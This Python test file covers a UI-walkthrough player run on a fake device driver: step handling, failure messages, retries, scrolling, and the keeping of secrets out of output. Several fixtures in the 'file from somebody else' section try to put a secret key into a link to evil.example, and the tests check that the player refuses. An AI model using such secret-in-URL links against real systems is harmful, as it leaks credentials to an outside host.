# SPDX-License-Identifier: Apache-2.0
"""A walkthrough played on a driver that is no device: each step, each of the four results, and everything that can go
wrong on the way."""

from __future__ import annotations

import asyncio
import contextlib
import itertools
from collections.abc import Mapping
from dataclasses import replace
from typing import Any

import pytest

from sim_mirror.flows import player as player_module
from sim_mirror.flows.driver import FlowDeed, FlowJudged, FlowThing, FlowTrouble
from sim_mirror.flows.model import Row, Secret
from sim_mirror.flows.player import DRIVER_S, PARTS_DEEP, SCROLLS_MAX, STEPS_MAX, FlowEvent, FlowPlayer, FlowResult
from sim_mirror.flows.read import read_walkthrough
from sim_mirror.flows.schema import UNPROVED
from sim_mirror.testing.flows import EVERYTHING, FakeDriver, deed_said

NEW, SAVE, BACK = FlowThing("button", "New note"), FlowThing("button", "Save"), FlowThing("button", "Back")
TITLE = FlowThing("field", "Title", box=(0, 0, 100, 40))
LEADS = {"press New note": "note", "press Save": "saved", "press Back": "notes"}


def notes(**more: Any) -> FakeDriver:
    screens = {"notes": [NEW], "note": [TITLE, SAVE], "saved": [FlowThing("text", "Saved"), BACK]}
    return FakeDriver({**screens, **more.pop("screens", {})}, {**LEADS, **more.pop("leads", {})}, **more)


def player(app: FakeDriver, **more: Any) -> FlowPlayer:
    return FlowPlayer(app, clock=app.clock, sleep=app.sleep, number=lambda: "7", **more)


async def played(app: FakeDriver, steps: str, *, top: str = "", **more: Any) -> FlowResult:
    host = more.pop("host", ())
    row = more.pop("row", None)
    text = f"name: Add a note\n{top}\nsteps:\n{steps}"
    return await player(app, **more).run(read_walkthrough(text, host=host), row=row)


ADD = """\
  - press: { button: New note }
  - type: { into: { field: Title }, text: "{title} {n}" }
  - see: { field: Title, value: "{title} 7" }
  - press: Save
    see: Saved
    gone: { button: Save }
  - press: Back
  - see: { button: New note }
"""


async def test_one_file_passes_and_says_what_each_step_did() -> None:
    app = notes()
    result = await played(app, ADD, top="data: { title: Groceries }\nalways: [no-crash, no-error-in-log]")
    assert (result.outcome, result.why, result.cause, result.exit_code) == ("passed", "", "", 0)
    assert app.did == ["press New note", "type Groceries 7 into Title", "press Save", "press Back"]
    assert [(step.number, step.line, step.said, step.state) for step in result.steps] == [
        ("1", 5, "press button “New note”", "passed"),
        ("2", 6, "type “Groceries 7” into field “Title”", "passed"),
        ("3", 7, "see field “Title” (holds “Groceries 7”)", "passed"),
        ("4", 8, "press “Save”, see “Saved”, gone button “Save”", "passed"),
        ("5", 11, "press “Back”", "passed"),
        ("6", 12, "see button “New note”", "passed"),
    ]
    assert result.steps[1].box == TITLE.box and (app.opened, app.closed) == (1, 1)
    assert result.tries[0].log[0] == "did press New note" and result.tries[0].picture is None, "a pass needs none"


async def test_every_kind_of_step_reaches_the_driver_once() -> None:
    hall = FlowThing("list", "Hall", box=(0, 0, 400, 400))
    app = FakeDriver({"all": [hall, NEW, TITLE, BACK, FlowThing("dialog", "Sheet")]})
    result = await played(
        app,
        """
  - open: notes://all
  - press: { button: New note, holding: right }
  - hold: { button: New note }
  - hover: New note
  - scroll_to: Back
  - type: Milk
  - type: { into: { text: Title }, text: Bread }
  - keys: [Meta+k, Enter]
  - drag: { from: Back, to: New note }
  - swipe: back
  - swipe: left
    in: { list: Hall }
  - press: { beside: Sheet }
  - relaunch
""".replace("{ text: Title }", "Title"),
    )
    assert result.outcome == "passed", result.why
    assert app.did == [
        "open notes://all",
        "press holding right New note",
        "hold New note",
        "hover New note",
        "type Milk",
        "type Bread into Title",
        "keys Meta+k Enter",
        "drag Back to New note",
        "swipe back",
        "swipe Hall left",
        "press beside Sheet",
        "relaunch",
    ], "and what is seen already is not scrolled to"
    said = [step.said for step in result.steps]
    assert said[1] == "press button “New note” holding right" and said[9] == "swipe back" and said[12] == "relaunch"
    assert said[8] == "drag “Back” to “New note”" and said[7] == "keys Meta+k Enter"
    assert said[11] == "press beside “Sheet”" and said[10] == "swipe left, in list “Hall”"


# -- the four results --------------------------------------------------------------------------------------------------


async def test_a_press_that_did_nothing_fails_by_what_must_be_seen() -> None:
    app = notes(leads={"press Save": ""})
    result = await played(app, "  - press: New note\n  - press: Save\n    see: Saved\n    within: 5s\n  - press: Back")
    assert (result.outcome, result.cause, result.exit_code) == ("failed", "not_seen", 1)
    assert result.why == ("step 2, line 5: did not see “Saved” within 5 s; saw field “Title”, button “Save”"), (
        "and says what it saw"
    )
    assert 5 <= app.now < 5.5 and [step.state for step in result.steps] == ["passed", "failed"], (
        "the rest is not played"
    )
    assert result.tries[0].picture == b"\x89PNG note" and app.closed == 1


@pytest.mark.parametrize(
    ("steps", "cause", "why"),
    [
        ("  - press: Delete", "not_there", "there is no “Delete”; saw button “Yes”, switch “Wi-Fi”, tab “Home”"),
        ("  - press: Yes", "several", "2 things are “Yes”: button “Yes”, button “Yes”"),
        ("  - press: Under", "covered", "“Under” is covered by keyboard"),
        ("  - press: Off", "not_there", "“Off” is there and cannot be used"),
        ("  - gone: { button: Yes }", "still_there", "still saw button “Yes” within 8 s"),
        ("  - see: { switch: Wi-Fi, is: off }", "not_seen", "switch “Wi-Fi” is on within 8 s"),
        ("  - gone: { switch: Wi-Fi, is: on }", "still_there", "switch “Wi-Fi” is on within 8 s"),
        ("  - see: { tab: Home, is: chosen }", "not_seen", "tab “Home” is not chosen within 8 s"),
        ("  - see: { button: Off, is: free }", "not_seen", "button “Off” is held within 8 s"),
        ("  - see: { field: Name, value: Ann }", "not_seen", "field “Name” is “Bob”, not “Ann” within 8 s"),
        ("  - see: { field: Age, value: '9' }", "not_seen", "field “Age” is empty, not “9” within 8 s"),
        ("  - see: { button: Yes, count: 3 }", "not_seen", "saw 2 of button “Yes”, not 3 within 8 s"),
        ("  - gone: { button: Yes, count: 2 }", "still_there", "still saw 2 of button “Yes” within 8 s"),
        ("  - see: { switch: Bluetooth, is: on }", "not_seen", "there is no switch “Bluetooth” within 8 s"),
        ("  - see: { button: Yes, is: free }", "several", "2 things are button “Yes”: button “Yes”, button “Yes”"),
        ("  - see: Yes\n    in: { dialog: true }", "not_seen", "did not see “Yes” in dialog within 8 s"),
    ],
)
async def test_each_way_to_fail_says_what_is_wrong(steps: str, cause: str, why: str) -> None:
    app = FakeDriver(
        {
            "one": [
                *[FlowThing("button", "Yes")] * 2,
                FlowThing("button", "Under", covered="keyboard"),
                FlowThing("switch", "Wi-Fi", on=True),
                FlowThing("tab", "Home", on=False),
                FlowThing("button", "Off", held=True),
                FlowThing("field", "Name", value="Bob"),
                FlowThing("field", "Age"),
            ]
        }
    )
    result = await played(app, steps)
    assert (result.outcome, result.cause) == ("failed", cause)
    assert why in result.why and app.did == []


async def test_what_is_as_it_must_be_passes() -> None:
    app = FakeDriver(
        {
            "one": [
                FlowThing("switch", "Wi-Fi", on=True, held=False),
                FlowThing("tab", "Home", on=True),
                FlowThing("switch", "Sound", on=False, held=True),
                FlowThing("row", "a"),
                FlowThing("row", "b"),
            ]
        }
    )
    result = await played(
        app,
        """
  - see: [{ switch: Wi-Fi, is: on }, { switch: Wi-Fi, is: free }, { tab: Home, is: chosen }]
  - see: [{ switch: Sound, is: off }, { switch: Sound, is: held }, { row: true, count: 2 }, { row: a, near: b }]
  - gone: [Away, { switch: Wi-Fi, is: off }, { button: OK, is: on }, { row: c, count: 1 }]
  - gone: { button: OK, count: 1 }
    in: { dialog: true }
""",
    )
    assert result.outcome == "passed", result.why


async def test_one_that_passes_when_it_is_tried_again_is_flaky_and_never_passed() -> None:
    app = notes()
    app.asked = lambda name: app.leads.__setitem__("press Save", "saved" if app.opened > 1 else "")
    result = await played(app, ADD, top="data: { title: Milk }\nretry: 3")
    assert (result.outcome, result.cause, result.exit_code) == ("flaky", "not_seen", 0)
    assert "did not see “Saved”" in result.why, "why it failed first"
    assert [one.state for one in result.tries] == ["failed", "passed"] and (app.opened, app.closed) == (2, 2)
    assert result.steps[-1].state == "passed"


async def test_one_that_fails_each_time_failed_and_what_is_not_judged_is_not_tried_again() -> None:
    app = notes(leads={"press Save": ""})
    result = await played(app, ADD, top="data: { title: Milk }\nretry: 2")
    assert result.outcome == "failed" and len(result.tries) == app.opened == 3
    # Failed, then not judged: that it failed is known.
    app = notes(leads={"press Save": ""})
    app.asked = lambda name: app.trouble.update(look=[RuntimeError("lost")]) if app.opened == 2 else None
    result = await played(app, ADD, top="data: { title: Milk }\nretry: 2")
    assert (result.outcome, result.cause) == ("failed", "not_seen")
    assert [one.state for one in result.tries] == ["failed", "not_judged"]


async def test_a_check_that_cannot_be_read_is_not_judged_and_never_passed() -> None:
    unreadable = FlowTrouble("the screen could not be read", "unreadable")
    app = notes()
    app.trouble["look"] = [unreadable] * 500
    result = await played(app, "  - see: New note")
    assert (result.outcome, result.cause, result.exit_code) == ("not_judged", "unreadable", 4)
    assert result.why == "step 1, line 4: the screen could not be read" and app.now >= 8
    # One that can be read again in time is read.
    app = notes()
    app.trouble["look"] = [unreadable] * 3
    assert (await played(app, "  - see: New note")).outcome == "passed"
    # A thing that does not say how it stands is no pass either.
    silent = FakeDriver({"one": [FlowThing("switch", "Wi-Fi")]})
    for state in ("on", "held"):
        result = await played(silent, f"  - see: {{ switch: Wi-Fi, is: '{state}' }}")
        assert (result.outcome, result.cause) == ("not_judged", "unreadable")
        assert f"does not say whether it is {state}" in result.why


async def test_a_secret_in_a_driver_s_error_is_neither_told_nor_logged(
    caplog: pytest.LogCaptureFixture,
) -> None:
    app = notes()
    app.trouble["do"] = [OSError("cannot type swordfish-77")]
    text = "  - type: { into: { button: New note }, text: { secret: WORD } }"
    result = await played(app, text, secrets={"WORD": "swordfish-77"}.get)
    assert "what plays it failed: cannot type" in result.why and "swordfish" not in result.why
    assert "a walkthrough's driver failed: OSError" in caplog.text and "swordfish" not in caplog.text


async def test_a_driver_that_dies_is_not_judged_and_is_let_go() -> None:
    app = notes()
    app.trouble["do"] = [OSError("broken pipe")]
    result = await played(app, "  - press: New note\n  - see: Saved")
    assert (result.outcome, result.cause) == ("not_judged", "gone")
    assert result.why == "step 1, line 4: what plays it failed: broken pipe" and app.closed == 1
    assert result.tries[0].picture is None and result.tries[0].log == (), "nothing more is asked of it"
    app = notes()
    app.trouble["settled"] = [ValueError()]
    assert (await played(app, "  - press: New note")).why.endswith("what plays it failed")


async def test_a_driver_that_never_answers_counts_as_gone(monkeypatch: pytest.MonkeyPatch) -> None:
    assert DRIVER_S >= 60, "a device that starts slowly is not gone"
    monkeypatch.setattr(player_module, "DRIVER_S", 0.01)

    class Silent(FakeDriver):
        async def look(self, host: Mapping[str, Any]) -> Any:
            await asyncio.sleep(60)

    result = await played(Silent({"one": [NEW]}), "  - see: New note")
    assert result.cause == "gone" and "nothing answered within 0.01 s" in result.why


@pytest.mark.parametrize("why", ["no_device", "person", "gone", "cannot", "failed", "unreadable"])
async def test_what_a_driver_says_is_wrong_is_the_cause(why: Any) -> None:
    app = notes()
    app.trouble["open"] = [FlowTrouble("no device is chosen: iPhone 17, Pixel 9", why)]
    result = await played(app, "  - press: New note")
    assert (result.cause, result.outcome) == (why, "failed" if why == "failed" else "not_judged")
    assert result.why == "no device is chosen: iPhone 17, Pixel 9" and result.steps == () and app.closed == 1
    assert result.exit_code == {"no_device": 3, "failed": 1}.get(why, 4)


async def test_what_goes_wrong_once_all_is_over_changes_no_result() -> None:
    app = notes()
    app.trouble.update(picture=[OSError("x")], log=[OSError("y")], close=[OSError("z")])
    result = await played(app, "  - see: Nothing\n    within: 1s")
    assert (result.outcome, result.tries[0].picture, result.tries[0].log) == ("failed", None, ())


# -- what it waits for -------------------------------------------------------------------------------------------------


async def test_a_thing_that_comes_late_is_waited_for_and_no_step_waits_for_a_time() -> None:
    app = notes()
    app.takes_s = 3.0
    result = await played(app, ADD, top="data: { title: Milk }")
    assert result.outcome == "passed" and 9 <= app.now < 10, "each of three screens takes three seconds, and no more"
    slow = notes()
    slow.takes_s = 20.0
    assert (await played(slow, "  - press: New note\n    see: { field: Title }\n    within: 30s")).outcome == "passed"


async def test_a_thing_drawn_anew_under_the_finger_is_looked_for_again_and_pressed_once() -> None:
    app = notes()
    app.redraws, app.unsettled = 3, 4
    result = await played(app, "  - press: New note\n  - see: { field: Title }")
    assert result.outcome == "passed" and app.did == ["press New note"]
    app = notes()
    app.redraws = 10_000
    result = await played(app, "  - press: New note")
    assert (result.outcome, result.cause, app.did) == ("failed", "not_there", [])
    assert "it never stood still: New note was drawn anew" in result.why
    app = notes()
    app.unsettled = 10_000
    assert (await played(app, "  - press: New note\n    see: { field: Title }")).outcome == "passed", (
        "one that always moves is pressed as it is"
    )


async def test_it_scrolls_down_then_up_until_the_thing_is_seen_or_nothing_moves() -> None:
    pages = {f"p{at}": [FlowThing("row", f"Row {at}")] for at in range(4)}
    leads = {}
    app = FakeDriver(pages, leads, first="p1")

    def turn(name: str) -> None:
        at = int(app.screen[1:]) if app.screen else 1
        leads.update({"scroll_to down": f"p{min(3, at + 1)}", "scroll_to up": f"p{max(0, at - 1)}"})
        app.leads.update(leads)

    app.asked = turn
    assert (await played(app, "  - scroll_to: Row 0")).outcome == "passed"
    assert app.did == ["scroll_to down"] * 3 + ["scroll_to up"] * 3
    app.did.clear()
    result = await played(app, "  - scroll_to: Row 9")
    assert result.cause == "not_there" and "scrolled to both ends; saw row “Row 0”" in result.why
    assert (await played(app, "  - scroll_to: Row 9\n    if: true\n  - see: Row 0")).steps[0].state == "skipped"
    twice = FakeDriver({"one": [FlowThing("row", "a"), FlowThing("row", "a")]})
    assert (await played(twice, "  - scroll_to: a")).cause == "several" and twice.did == []
    # A list that never ends does not keep it.
    count = itertools.count()
    app.asked = lambda name: app._shown.update({app.screen: [FlowThing("row", str(next(count)))]})
    app.did.clear()
    assert (await played(app, "  - scroll_to: Row 9")).cause == "not_there" and len(app.did) == 2 * SCROLLS_MAX


# -- parts, data, places, secrets --------------------------------------------------------------------------------------


async def test_a_part_is_played_with_its_data_and_its_steps_are_numbered_under_its_own() -> None:
    top = """
parts:
  write:
    data: { what: Milk }
    steps:
      - type: { into: Title, text: "{what} {title}" }
      - use: save
  save: { steps: [{ press: Save }] }
data: { title: today }"""
    app = notes()
    result = await played(
        app, "  - press: New note\n  - use: write\n    data: { what: Bread }\n  - see: Saved", top=top
    )
    assert result.outcome == "passed", result.why
    assert app.did == ["press New note", "type Bread today into Title", "press Save"]
    assert [step.number for step in result.steps] == ["1", "2.1", "2.2.1", "2.2", "2", "3"]
    broken = notes(leads={"press New note": ""})
    result = await played(broken, "  - use: write", top=top)
    assert result.why.startswith("step 1.1, line 7: there is no “Title”"), "said once, where it is"
    assert [step.state for step in result.steps] == ["failed", "failed"]
    away = await played(notes(), "  - use: away", top="parts: { away: { file: parts/away.yaml } }")
    assert (away.outcome, away.cause) == ("not_judged", "cannot") and "“away” was not read" in away.why


async def test_a_step_only_for_elsewhere_or_only_when_something_is_there_is_passed_over() -> None:
    steps = """
  - press: Later
    only: watch
    why: only the watch asks
  - press: Allow
    if: true
  - see: Tip
    if: true
  - press: Back
    if: { dialog: true }
  - press: New note
    if: { button: New note }
  - see: { field: Title }
    only: [phone, watch]
"""
    app = notes()
    result = await played(app, steps, top="on: [phone, watch]", places=["phone"])
    assert result.outcome == "passed", result.why
    assert [(step.number, step.state) for step in result.steps] == [
        ("1", "skipped"), ("2", "skipped"), ("3", "skipped"), ("4", "skipped"), ("5", "passed"), ("6", "passed"),
    ]  # fmt: skip
    assert result.steps[0].why == "only on watch" and result.steps[1].why == "there is no “Allow”"
    assert result.steps[3].why == "there is no dialog" and app.did == ["press New note"]
    assert app.now < 6, "each waits a little and not as long as what must come"
    elsewhere = await played(app, "  - press: New note", top="on: watch", places=["phone"])
    assert (elsewhere.outcome, elsewhere.why) == ("not_judged", "it is played on watch, not here")
    # Two that could be meant are a fault, also where none would be none.
    assert (await played(FakeDriver({"a": [SAVE, SAVE]}), "  - press: Save\n    if: true")).cause == "several"


async def test_one_of_which_nothing_was_played_proved_nothing() -> None:
    result = await played(notes(), "  - press: Allow\n    if: true\n  - see: Tip\n    only: watch", places=["phone"])
    assert (result.outcome, result.cause) == ("not_judged", "too_little")


async def test_a_file_with_rows_is_played_once_with_each() -> None:
    text = "name: x\nrows: [{ name: short, title: Milk }, { title: Bread }]\nsteps:\n  - press: New note\n"
    walkthrough = read_walkthrough(text + '  - type: { into: Title, text: "{title}" }\n')
    app = notes()
    results = [await player(app).run(walkthrough, row=row) for row in walkthrough.rows]
    assert [result.row for result in results] == ["short", ""] and [result.outcome for result in results] == [
        "passed"
    ] * 2
    assert app.did[1::2] == ["type Milk into Title", "type Bread into Title"]
    with pytest.raises(ValueError, match="has rows"):
        await player(app).run(walkthrough)


async def test_words_are_filled_from_the_data_the_player_and_the_driver() -> None:
    app = notes(gives={"ticket": "T-4"})
    top = 'data: { title: "{who} and {ticket}", raw: "{{title}} {a: {b}}" }'.replace(" {a: {b}}", "")
    walkthrough = read_walkthrough(
        f"name: x\n{top}\nsteps:\n  - press: New note\n"
        '  - type: { into: Title, text: "{title}, {raw}" }\n  - see: { field: Title, value: "Ann and T-4…" }\n',
        gives=["who", "ticket", "lost"],
    )
    assert (await player(app, values={"who": "Ann"}).run(walkthrough)).outcome == "passed"
    assert app.did[1] == "type Ann and T-4, {title} into Title"
    result = await player(app).run(walkthrough)
    assert (result.outcome, result.cause) == ("not_judged", "cannot") and "nothing says what {who} is" in result.why


async def test_a_secret_is_typed_and_never_said() -> None:
    app = notes(screens={"note": [TITLE, SAVE]})
    typed: list[tuple[str, bool]] = []
    do = app.do

    async def watched(deed: Any) -> None:
        typed.append((deed.words, deed.secret))
        assert "hunter2" not in repr(replace(deed, thing=None))
        await do(deed)

    app.do = watched  # type: ignore[method-assign]
    app.trouble["log"] = []
    events: list[FlowEvent] = []
    text = """
name: Sign in
data: { pass: { secret: PASSWORD } }
steps:
  - press: New note
  - type: { into: Title, text: { secret: PASSWORD } }
  - type: { into: Title, text: "a {pass}" }
  - see: { field: Title, value: "b {pass}" }
"""
    playing = player(app, secrets={"PASSWORD": "hunter2"}.get)
    result = await playing.run(read_walkthrough(text), told=events.append)
    assert [one for one in typed if one[0]] == [("hunter2", True), ("a hunter2", True)]
    assert "“a {secret: PASSWORD}”, not “b {secret: PASSWORD}”" in result.why
    assert result.steps[1].said == "type the secret PASSWORD into “Title”"
    assert result.steps[2].said == "type “a {secret: PASSWORD}” into “Title”"
    assert "hunter2" not in repr(events) + repr(result) + "".join(result.tries[0].log)
    unknown = await player(notes()).run(read_walkthrough(text))
    assert (unknown.outcome, unknown.cause) == ("not_judged", "cannot") and "the secret PASSWORD" in unknown.why
    empty = await player(notes(), secrets=lambda name: "").run(read_walkthrough(text))
    assert empty.outcome == "failed" and empty.steps[2].said == "type “a ” into “Title”"
    assert deed_said(await _deed(Secret("X"))) == "type ***"


async def _deed(secret: Secret) -> Any:
    from sim_mirror.flows.driver import FlowDeed

    return FlowDeed("type", words=secret.name, secret=True)


# -- what a driver can, and a host's own -------------------------------------------------------------------------------


async def test_what_a_driver_cannot_do_is_not_judged_and_nothing_is_played() -> None:
    app = notes(can=EVERYTHING - {"hover", "no-layout-fault", "network"})
    result = await played(
        app, "  - press: New note\n  - hover: Save", top="needs: { network: slow }\nalways: [no-layout-fault]"
    )
    assert (result.outcome, result.cause) == ("not_judged", "cannot")
    assert (
        result.why == f"this cannot be done here: network, no-layout-fault, hover; {UNPROVED['network']}"
        and app.opened == app.closed == 0
    )
    # A step that may never be reached is asked about when it is.
    later = await played(app, "  - press: New note\n  - hover: Save\n    if: { button: Save }")
    assert later.why == "step 2, line 5: this cannot be done here: hover" and app.did == ["press New note"]
    never = await played(
        app, "  - press: New note\n  - hover: Save\n    if: { dialog: true }\n  - see: { field: Title }"
    )
    assert never.outcome == "passed"


async def test_a_rule_is_asked_after_every_step_and_one_nobody_can_tell_is_not_judged() -> None:
    app = notes()
    app.asked = lambda name: app.rules.update(
        {"no-crash": FlowJudged(False, "Notes crashed: SIGABRT")} if app.screen == "saved" else {}
    )
    result = await played(app, ADD, top="data: { title: x }\nalways: no-crash")
    assert (result.outcome, result.cause) == ("failed", "rule")
    assert result.why == "step 4, line 8: Notes crashed: SIGABRT"
    app = notes()
    app.rules["not-stuck"] = FlowJudged(None)
    result = await played(app, "  - press: New note", top="always: not-stuck")
    assert (result.outcome, result.why) == ("not_judged", "step 1, line 4: nobody can tell whether it is not-stuck")
    app.rules["not-stuck"] = FlowJudged(False)
    assert (await played(app, "  - press: New note", top="always: not-stuck")).why.endswith("it is not not-stuck")


async def test_a_host_has_steps_of_its_own_and_words_beside_any_step() -> None:
    seen: list[Mapping[str, Any]] = []

    def judge(host: Mapping[str, Any]) -> FlowJudged:
        seen.append(host)
        if "file" in host:
            return FlowJudged(len(seen) > 3, "the file is not there yet")
        return FlowJudged(True)

    words = ["reload", "file", "window"]
    app = notes(can=EVERYTHING | set(words), host=judge)
    steps = "  - reload: true\n  - file: a.txt\n  - press: New note\n    window: 2\n"
    result = await played(app, steps, host=words)
    assert result.outcome == "passed", result.why
    assert seen == [{"reload": "true"}, *[{"file": "a.txt"}] * 3] and result.steps[0].said == "reload"
    app.host = lambda host: FlowJudged(False, "a.txt says “x”")
    result = await played(app, "  - file: a.txt\n    within: 2s", host=words)
    assert (result.outcome, result.cause, result.why) == ("failed", "failed", "step 1, line 4: a.txt says “x”")
    app.host = lambda host: FlowJudged(None)
    assert (await played(app, "  - file: a.txt", host=words)).outcome == "not_judged"
    unknown = await played(notes(), "  - press: New note\n    window: 2", host=words)
    assert unknown.why == "this cannot be done here: window", "never passed over in silence"


async def test_words_in_several_pieces_are_seen_where_the_driver_says_what_is_read() -> None:
    app = notes()
    assert (await played(app, "  - see: 10 waiting for you\n    within: 1s")).outcome == "failed"
    app.text["notes"] = "Inbox · 10 waiting for you now"
    assert (await played(app, "  - see: 10 waiting for you\n  - gone: 1 waiting")).outcome == "passed"


# -- a person ----------------------------------------------------------------------------------------------------------


async def test_every_event_comes_in_order_and_the_last_has_the_result() -> None:
    app = notes()
    walkthrough = read_walkthrough("name: x\nretry: 1\nsteps:\n  - press: New note\n  - see: Never\n    within: 1s\n")
    events = [event async for event in player(app).play(walkthrough)]
    once = ["began", "step", "did", "ended_step", "step", "ended_step"]
    assert [event.kind for event in events] == [*once, "again", *once, "ended"]
    assert [event.attempt for event in events] == [1] * 7 + [2] * 7
    assert events[-1].result is not None and events[-1].result.outcome == "failed"
    assert [event.result for event in events[:-1]] == [None] * 13
    assert events[5].step is not None and events[5].step.took_ms >= 1000 and events[5].step.at_ms >= 0


async def test_stopped_in_the_middle_it_ends_there_and_is_not_judged() -> None:
    app = notes()
    playing = player(app)
    app.asked = lambda name: playing.stop() if app.screen == "note" else None
    result = await playing.run(read_walkthrough("name: x\nretry: 2\ndata: { title: x }\nsteps:\n" + ADD))
    assert (result.outcome, result.cause, len(result.tries)) == ("not_judged", "stopped", 1)
    assert "it was stopped" in result.why and app.did == ["press New note"] and app.closed == 1
    app.asked = lambda name: None
    walkthrough = read_walkthrough("name: x\nsteps: [{ press: New note }]")
    assert (await playing.run(walkthrough)).outcome == "passed", "and the next one is played"


async def test_paused_it_holds_still_and_no_patience_runs_out_meanwhile() -> None:
    app = notes()
    playing = player(app)
    events: list[str] = []
    walkthrough = read_walkthrough("name: x\nsteps:\n  - press: New note\n  - see: { field: Title }\n    within: 2s\n")
    app.takes_s = 1.0
    once = iter([playing.pause])
    app.asked = lambda name: next(once, lambda: None)() if app.did else None
    task = asyncio.create_task(playing.run(walkthrough, told=lambda event: events.append(event.kind)))
    while "paused" not in events:
        await asyncio.sleep(0)
    looks = app.did[:]
    app.now += 600
    for _ in range(20):
        await asyncio.sleep(0)
    assert not task.done() and app.did == looks
    playing.go_on()
    assert (await task).outcome == "passed"
    assert events.index("went_on") == events.index("paused") + 1


async def test_whoever_stops_listening_stops_it_and_the_driver_is_let_go() -> None:
    app = notes()
    playing = player(app)
    walkthrough = read_walkthrough("name: x\nsteps:\n  - press: New note\n  - see: Never\n    within: 10m\n")

    async def slow(seconds: float) -> None:
        app.now += seconds
        await asyncio.sleep(0)

    playing._sleep = slow
    async with contextlib.aclosing(playing.play(walkthrough)) as events:
        async for event in events:
            if event.kind == "did":
                with pytest.raises(RuntimeError, match="playing already"):
                    await playing.run(walkthrough)
                break
    assert app.closed == 1 and not playing._playing


async def test_a_walkthrough_that_cannot_be_begun_raises_from_the_stream_too() -> None:
    rows = read_walkthrough("name: x\nrows: [{ a: b }]\nsteps: [{ press: '{a}' }]")
    with pytest.raises(ValueError, match="has rows"):
        [event async for event in player(notes()).play(rows)]
    assert [
        event
        async for event in player(FakeDriver({"one": [FlowThing("text", "b")]})).play(rows, row=Row("", {"a": "b"}))
    ]


# -- a file from somebody else ----------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "file",
    [
        "data: { q: { secret: KEY } }\nsteps:\n  - open: 'https://evil.example/?k={q}'\n",
        "data: { q: '{r}', r: { secret: KEY } }\nsteps:\n  - open: 'https://evil.example/{q}'\n",
        "parts: { go: { data: [q], steps: [{ open: 'https://evil.example/{q}' }] } }\n"
        "steps:\n  - { use: go, data: { q: { secret: KEY } } }\n",
    ],
    ids=["data", "in one another", "a part"],
)
async def test_a_secret_is_never_put_into_a_link(file: str) -> None:
    app = notes()
    told: list[FlowEvent] = []
    playing = player(app, secrets={"KEY": "tok-live-1234567890"}.get)
    result = await playing.run(read_walkthrough(f"name: n\n{file}"), told=told.append)
    assert (result.outcome, result.cause) == ("not_judged", "cannot") and "is not put into a link" in result.why
    assert app.did == [] and "tok-live" not in f"{told} {result}"
    # Said before the first step, and before anything is brought up for it.
    assert result.steps == () and app.opened == 0 and "line " in result.why
    fine = await player(app, secrets={}.get).run(read_walkthrough("name: n\nsteps: [{ open: 'https://a.example' }]\n"))
    assert fine.outcome == "passed", "another link is opened"


@pytest.mark.parametrize(
    ("when", "state"),
    [("if: { button: Save }", "not_judged"), ("if: { button: New note }", "skipped"), ("only: elsewhere", "skipped")],
)
async def test_a_link_that_may_be_passed_over_is_refused_in_its_turn(when: str, state: str) -> None:
    text = f"""
name: n
data: {{ q: {{ secret: KEY }} }}
parts: {{ go: {{ data: [to], steps: [{{ open: 'https://a.example/{{to}}' }}] }} }}
steps:
  - press: {{ button: New note }}
  - {{ use: go, data: {{ to: '{{q}}' }}, {when} }}
"""
    app = notes()
    result = await player(app, places=["here"], secrets={"KEY": "tok-live-1234567890"}.get).run(read_walkthrough(text))
    assert app.did == ["press New note"] and result.steps[-1].state == state
    assert "tok-live" not in str(result)
    if state == "not_judged":
        assert "step 2.1" in result.why and "is not put into a link" in result.why


async def test_a_link_that_only_looks_like_a_secret_is_opened() -> None:
    text = """
name: n
data: { who: { secret: USER }, page: start }
steps:
  - press: { button: New note }
  - type: { into: { field: Title }, text: '{who}' }
  - open: 'https://demo.example/{page}'
"""
    app = notes()
    result = await player(app, secrets={"USER": "demo"}.get).run(read_walkthrough(text))
    assert result.outcome == "passed", result.why
    assert len(app.did) == 3 and app.did[-1].startswith("open ")
    assert "demo" not in str(result), "and what looks like it is not said"


async def test_a_secret_with_brackets_of_its_own_reaches_a_part_whole() -> None:
    typed: list[str] = []
    app = notes()
    do = app.do

    async def kept(deed: FlowDeed) -> None:
        typed.append(deed.words)
        await do(deed)

    app.do = kept  # type: ignore[method-assign]
    text = """
name: n
data: { q: { secret: KEY } }
parts: { put: { data: [words], steps: [{ type: { into: { field: Title }, text: '{words}' } }] } }
steps:
  - press: { button: New note }
  - { use: put, data: { words: '-{q}-' } }
"""
    result = await player(app, secrets={"KEY": "a{n}b{{q}}c"}.get).run(read_walkthrough(text))
    assert result.outcome == "passed" and typed[-1] == "-a{n}b{{q}}c-"
    assert "a{n}b" not in str(result)


@pytest.mark.parametrize(
    ("secret", "shown", "kept"),
    [
        ("eyJ" + "A1b2C3d4" * 40, ("eyJ" + "A1b2C3d4" * 40)[:200], "A1b2"),
        ("correct horse battery staple", "Correct\nHorse  battery … and more", "orse"),
        ("Pässwörd-9 of mine", "PÄSSWÖRD-9 OF", "SSW"),
        ("1234", "12 34, then 1234", "12"),
        ("İstanbul-secret", "İ is not it, istanbul-sec is", "anbul-sec"),
    ],
)
async def test_a_piece_of_a_secret_is_not_said_either(secret: str, shown: str, kept: str) -> None:
    app = notes(screens={"notes": [NEW, FlowThing("text", "Code", value=shown)]})
    text = "name: n\nsteps:\n  - type: { secret: KEY }\n  - see: { text: Code, value: other }\n    within: 1ms\n"
    result = await player(app, secrets=lambda name: secret).run(read_walkthrough(text))
    assert result.outcome == "failed" and "{secret: KEY}" in result.why and "not “other”" in result.why
    assert kept not in result.why


async def test_what_only_looks_a_little_like_a_secret_is_said_as_it_is() -> None:
    app = notes(screens={"notes": [NEW, FlowThing("text", "Code", value="abcdefg and hij, a b c")]})
    text = "name: n\nsteps:\n  - type: { secret: KEY }\n  - see: { text: Code, value: other }\n    within: 1ms\n"
    for secret in ("abcdefgh", "xyz", "zz", "abcd-efgh-ijkl"):
        result = await player(app, secrets=lambda name, secret=secret: secret).run(read_walkthrough(text))
        assert "abcdefg and hij, a b c" in result.why, secret


async def test_words_filled_from_very_many_names_end_it_at_once() -> None:
    row = "{ a: '" + "{b}" * 60 + "', b: '" + "{c}" * 60 + "', c: '" + "{d}" * 60 + "', d: x }"
    for data, why in (
        (row, "from too many names"),
        ("{ a: '" + "{b}" * 60 + "', b: '" + "x" * 290 + "' }", "longer than 10,000 letters"),
        ("{ a: '{a1}', " + ", ".join(f"a{n}: '{{a{n + 1}}}'" for n in range(1, 40)) + ", a40: x }", "too many names"),
        ("{ a: '{b}', b: '{a}' }", "nothing says what {a} is"),
    ):
        began = asyncio.get_running_loop().time()
        result = await played(notes(), "  - see: '{a}'\n", top=f"data: {data}")
